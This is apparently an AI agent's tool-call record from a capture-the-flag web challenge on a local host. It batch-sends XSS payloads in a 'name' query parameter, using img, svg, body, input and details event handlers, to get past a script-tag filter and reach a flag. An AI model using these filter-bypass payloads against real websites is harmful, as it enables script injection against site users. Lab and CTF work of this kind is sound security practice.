# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 测试事件处理器payload绕过script标签过滤","directly_call_identifier":"page_name_event_handler_xss","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32787","concurrent":5,"delay-seconds":0,"https":"auto","keyword":"XSS","max-body-size":4096,"method":"GET","paths":"/page?name=\u003cimg src=x onerror=alert('XSS')\u003e\n/page?name=\u003csvg onload=alert('XSS')}\u003e\n/page?name=\u003cbody onload=alert('XSS')}\u003e\n/page?name=\u003cinput onfocus=alert('XSS') autofocus\u003e\n/page?name=\u003cdetails open ontoggle=alert('XSS')}\u003e","redirect-times":3,"timeout":10},"next_movements":[{"content":"尝试事件处理器payload绕过script过滤触发XSS","id":"extract_flag","op":"doing"}]}
```

